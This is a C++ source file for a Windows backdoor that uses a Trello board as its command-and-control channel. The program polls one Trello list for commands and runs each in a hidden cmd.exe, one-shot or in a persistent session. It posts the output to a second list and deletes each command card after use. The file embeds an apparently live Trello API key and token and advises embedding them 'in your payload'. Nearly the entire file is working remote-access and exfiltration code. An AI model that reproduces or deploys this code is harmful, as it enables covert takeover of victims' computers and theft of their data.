// target.cpp (interactive version)
// Compile: cl /EHsc target.cpp /link winhttp.lib

#include "http_utils.h"
#include <cstdio>
#include <thread>
#include <chrono>
#include <iostream>
#include <vector>
#include <string>
// #pragma comment(linker, "/SUBSYSTEM:WINDOWS")

// --- Configuration (embed these in your payload) ---

// API_KEY: this identifies your Trello application
const std::string API_KEY  = "a2375382ce03d69998c5f008cea2d7fa";
// TOKEN: this is your Trello user token, which allows access to your boards and lists
const std::string TOKEN    = "ATTA2fca34e54d2c1c8c415d35b806fd182c0ac1f2b5f92e555c4f0c53b3df5c75e4B1BBAEDA";
// BOARD_ID: this is the ID of the board where you want to manage cards
const std::string BOARD_ID = "sIW51uJ8";
// COMMANDS_LIST_ID: this is the ID of the list where you will post commands
const std::string COMMANDS_LIST_ID = "6a6ca4a36f0fdda9c3e26595";
// RESULTS_LIST_ID: this is the ID of the list where you will fetch results
const std::string RESULTS_LIST_ID  = "6a6cb0d238443b157e6481cc";


// --- Global session handles ---
HANDLE g_hShellStdinWrite  = NULL;
HANDLE g_hShellStdoutRead  = NULL;
HANDLE g_hShellProcess     = NULL;
bool   g_sessionActive     = false;

// Unique marker to signal end of command output
const std::string END_MARKER = "___CMD_END___";

// --- Helpers (BuildPath, JsonEscape, ExecCommand, PostResults, DeleteCommandCard) unchanged ---
// ... (keep them from your original target.cpp) ...
// For brevity, I include only the modified ExecCommand and the new session functions.

std::wstring BuildPath(const std::string& endpoint) {
    std::string full = endpoint;
    if (full.find('?') != std::string::npos)
        full += "&key=" + API_KEY + "&token=" + TOKEN;
    else
        full += "?key=" + API_KEY + "&token=" + TOKEN;
    return std::wstring(full.begin(), full.end());
}

// Execute a command and capture its output.
std::string ExecCommand(const std::string& cmd) {
    std::string output;
    // hRead and hWrite are the read and write ends of the pipe.
    HANDLE hRead, hWrite;
    // TRUE field indicates child processes may inherit these handles.
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) return "CreatePipe failed";

    // Set up STARTUPINFO to redirect stdout and stderr to the pipe.
    STARTUPINFO si = { sizeof(si) };
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = hWrite;
    si.hStdError  = hWrite;

    // Create the child process to run the command.
    PROCESS_INFORMATION pi = {0};
    // cmd.exe /c <cmd>
    // /c switch means: Execute the command and then terminate.
    std::string cmdLine = "cmd.exe /c " + cmd;
    std::vector<char> cmdLineBuf(cmdLine.begin(), cmdLine.end());
    cmdLineBuf.push_back('\0');

    // Execute the command
    if (CreateProcess(NULL, cmdLineBuf.data(), NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi)) {
        // Close the write end of the pipe in the parent process, so we can read from the read end.
        CloseHandle(hWrite);
        char buf[4096];
        DWORD read;
        // Read the output of the command from the pipe.
        while (ReadFile(hRead, buf, sizeof(buf), &read, NULL) && read > 0)
            output.append(buf, read);
        CloseHandle(hRead);
        WaitForSingleObject(pi.hProcess, INFINITE);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else {
        CloseHandle(hWrite);
        CloseHandle(hRead);
        return "Failed to execute command";
    }
    return output;
}

std::string JsonEscape(const std::string& s) {
    // same as before
    std::string out;
    out.reserve(s.size() + 10);
    for (char c : s) {
        switch (c) {
            case '"':  out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\b': out += "\\b";  break;
            case '\f': out += "\\f";  break;
            case '\n': out += "\\n";  break;
            case '\r': out += "\\r";  break;
            case '\t': out += "\\t";  break;
            default:
                if ((unsigned char)c < 0x20) {
                    char buf[8];
                    snprintf(buf, sizeof(buf), "\\u%04x", (unsigned char)c);
                    out += buf;
                } else {
                    out += c;
                }
        }
    }
    return out;
}

// [NEW] Start a persistent cmd.exe and set up pipes
bool StartSession() {
    if (g_sessionActive) return true; // already active

    // Input Pipe (Stdin): Receives data from the main program (hChildStdinWrite) and sends it to cmd.exe (hChildStdinRead).
    HANDLE hChildStdinRead, hChildStdinWrite;

    // Output Pipe (Stdout): Captures output from cmd.exe (hChildStdoutWrite) and sends it to the main program (hChildStdoutRead).
    HANDLE hChildStdoutRead, hChildStdoutWrite;

    // SECURITY_ATTRIBUTES sa: Setting bInheritHandle = TRUE allows child processes created by this process to inherit handles created with these attributes.
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };

    if (!CreatePipe(&hChildStdoutRead, &hChildStdoutWrite, &sa, 0)) return false;
    if (!CreatePipe(&hChildStdinRead, &hChildStdinWrite, &sa, 0)) {
        CloseHandle(hChildStdoutRead);
        CloseHandle(hChildStdoutWrite);
        return false;
    }

    // Ensure the write end of stdin and read end of stdout are not inherited

    // Purpose: Prevents deadlocks and resource leakage.

    // Why this is needed: By default, all handles created with sa are set to be inherited by the child process. However, the child process (cmd.exe) only needs hChildStdinRead and hChildStdoutWrite.

    // Calling SetHandleInformation with a flag of 0 ensures the parent's control handles (hChildStdinWrite and hChildStdoutRead) remain private to the parent process.
    SetHandleInformation(hChildStdinWrite, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(hChildStdoutRead, HANDLE_FLAG_INHERIT, 0);

    PROCESS_INFORMATION pi = {0};
    STARTUPINFO si = { sizeof(si) };
    // STARTF_USESTDHANDLES: Tells the OS to use the handle values specified in hStdInput, hStdOutput, and hStdError instead of standard console windows.
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    // SW_HIDE: Starts the child process with a hidden window, preventing cmd.exe from popping up on the user's screen.
    si.wShowWindow = SW_HIDE;
    // hStdInput is bound to the read-end of the Stdin pipe.
    si.hStdInput  = hChildStdinRead;
    // hStdOutput and hStdError are both bound to the write-end of the Stdout pipe
    si.hStdOutput = hChildStdoutWrite;
    si.hStdError  = hChildStdoutWrite;   // stderr goes to same pipe

    //std::string cmdLine = "cmd.exe";
    std::string cmdLine = "cmd.exe /D /Q";
    std::vector<char> cmdBuf(cmdLine.begin(), cmdLine.end());
    cmdBuf.push_back('\0');

    // CreateProcess Parameters:

    // bInheritHandles = TRUE: Instructs Windows to copy all inheritable handles into the new process environment.

    // cmdBuf: A mutable C-style string containing "cmd.exe". CreateProcess requires a non-const buffer for command-line execution parameters.

    // When this executes, Windows launches cmd.exe in the background with its input and output redirected into our created pipes.

    std::cout << "[*] Starting cmd.exe session...\n";

    if (!CreateProcess(NULL, cmdBuf.data(), NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi)) {
        CloseHandle(hChildStdinRead);
        CloseHandle(hChildStdinWrite);
        CloseHandle(hChildStdoutRead);
        CloseHandle(hChildStdoutWrite);
        return false;
    }

    std::cout << "[+] cmd.exe session started.\n";

    // Close the ends we don't need
    CloseHandle(hChildStdinRead);
    CloseHandle(hChildStdoutWrite);

    // Store the handles we'll use
    g_hShellStdinWrite = hChildStdinWrite;
    g_hShellStdoutRead = hChildStdoutRead;
    g_hShellProcess    = pi.hProcess;
    CloseHandle(pi.hThread);   // we don't need the thread handle
    g_sessionActive = true;
    return true;
}

// [NEW] Stop the persistent shell
void StopSession() {
    if (!g_sessionActive) return;

    // Try graceful exit first
    std::string exitCmd = "exit\r\n";
    DWORD written;
    WriteFile(g_hShellStdinWrite, exitCmd.c_str(), (DWORD)exitCmd.size(), &written, NULL);

    // Wait a moment, then terminate
    WaitForSingleObject(g_hShellProcess, 2000);
    TerminateProcess(g_hShellProcess, 0);

    CloseHandle(g_hShellStdinWrite);
    CloseHandle(g_hShellStdoutRead);
    CloseHandle(g_hShellProcess);

    g_hShellStdinWrite = NULL;
    g_hShellStdoutRead = NULL;
    g_hShellProcess    = NULL;
    g_sessionActive    = false;
}

// [NEW] Feed a command to the live shell and return its output

std::string FeedCommand(const std::string& cmd) {
    if (!g_sessionActive) return "No active session";

    std::string fullCmd = cmd + " & echo " + END_MARKER + "\r\n";
    std::cout << "[*] Sending command: " << fullCmd << std::endl;

    DWORD written;
    if (!WriteFile(g_hShellStdinWrite, fullCmd.c_str(), (DWORD)fullCmd.size(), &written, NULL)){
        std::cerr << "[-] Error: Failed to write to shell stdin.\n";
        return "Write to shell failed";
    }

    std::string output;
    char buf[4096];
    DWORD read;
    DWORD bytesAvail = 0;

    // Read output until we see the marker
    while (ReadFile(g_hShellStdoutRead, buf, sizeof(buf), &read, NULL) && read > 0) {
        output.append(buf, read);
        std::cout << "[*] Read " << read << " bytes from shell stdout.\n";

        // 1. Stop when the marker appears (even if there is no preceding \r\n)
        if (output.find(END_MARKER) != std::string::npos) {
            
            // 2. Give cmd.exe a tiny fraction of a second to push the trailing prompt (e.g., C:\>) into the pipe
            std::this_thread::sleep_for(std::chrono::milliseconds(50));
            
            // 3. Drain the pipe of the leftover prompt so it doesn't pollute your NEXT command
            while (PeekNamedPipe(g_hShellStdoutRead, NULL, 0, NULL, &bytesAvail, NULL) && bytesAvail > 0) {
                if (ReadFile(g_hShellStdoutRead, buf, sizeof(buf), &read, NULL) && read > 0) {
                    output.append(buf, read);
                }
            }
            break;
        }
    }

    std::cout << "[*] Received raw output size: " << output.size() << std::endl;

    // 4. Remove the marker and everything after it (which safely erases the drained prompt too)
    size_t markerPos = output.find(END_MARKER);
    if (markerPos != std::string::npos) {
        output.erase(markerPos);
        
        // Clean up any trailing newline left immediately before the marker
        while (!output.empty() && (output.back() == '\n' || output.back() == '\r')) {
            output.pop_back();
        }
    }
    
    std::cout << "[*] Final output after cleanup:\n" << output << std::endl;
    return output;
}

void PostResults(const std::string& command, const std::string& result) {
    // 1. Build JSON body
    std::string jsonBody =
        "{\"idList\":\"" + JsonEscape(RESULTS_LIST_ID) +
        "\",\"name\":\"" + JsonEscape(command.substr(0, 50)) +   // limit name length
        "\",\"desc\":\"" + JsonEscape(result) + "\"}";

    // 2. URL only contains auth
    std::string urlPath = "/1/cards?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());

    // 3. POST with JSON body
    std::string response = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);

    // Optional: check response for errors (debug)
    // printf("PostResults response: %s\n", response.c_str());
}

void DeleteCommandCard(const std::string& cardId) {
    std::string deletePath = "/1/cards/" + cardId;
    std::wstring wDeletePath = BuildPath(deletePath);
    HttpDelete(L"api.trello.com", wDeletePath.c_str());
}

// --- Main loop (modified) ---
// int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
int main() {
    while (true) {
        // Polling: The while (true) loop keeps the program running indefinitely.

        // Fetching Tasks: Every iteration constructs an HTTP GET request to Trello's API to fetch open cards from the specified list (COMMANDS_LIST_ID).

        // Error / Empty Check: If cardsJson returns empty (e.g., due to a network error or empty list), the application sleeps for 5 seconds using std::this_thread::sleep_for and restarts the loop.

        std::string listPath = "/1/lists/" + COMMANDS_LIST_ID + "/cards?filter=open";
        std::wstring wListPath = BuildPath(listPath);
        std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
        if (cardsJson.empty()) {
            std::this_thread::sleep_for(std::chrono::seconds(5));
            continue;
        }

        // Extraction: The program parses the returned JSON array to extract the ID of the card and its Name (which holds the text command to be executed).

        // Queue Handling: It processes the first card in the list (cardIds[0] and cardNames[0]).

        std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");
        std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");

        if (!cardIds.empty()) {
            std::string cmdId   = cardIds[0];
            std::string command = cardNames[0];

            // [NEW] Session control commands
            if (command == "!session_start") {
                if (!g_sessionActive) {
                    if (StartSession()) {
                        PostResults("!session_start", "Session started.");
                    } else {
                        PostResults("!session_start", "Failed to start session.");
                    }
                } else {
                    PostResults("!session_start", "Session already active.");
                }
                DeleteCommandCard(cmdId);
            }
            else if (command == "!session_stop") {
                if (g_sessionActive) {
                    StopSession();
                    PostResults("!session_stop", "Session stopped.");
                } else {
                    PostResults("!session_stop", "No active session.");
                }
                DeleteCommandCard(cmdId);
            }
            else if (g_sessionActive) {
                // Feed command to the live shell
                std::string result = FeedCommand(command);
                // If the shell died unexpectedly, clean up
                DWORD exitCode;
                if (!GetExitCodeProcess(g_hShellProcess, &exitCode) || exitCode != STILL_ACTIVE) {
                    StopSession();
                    result += "\n[Shell terminated unexpectedly]";
                }
                PostResults(command, result);
                DeleteCommandCard(cmdId);
            }
            else {
                // One-shot execution (original behaviour)
                std::string result = ExecCommand(command);
                PostResults(command, result);
                DeleteCommandCard(cmdId);
            }
        }

        std::this_thread::sleep_for(std::chrono::seconds(5));
    }
    return 0;
}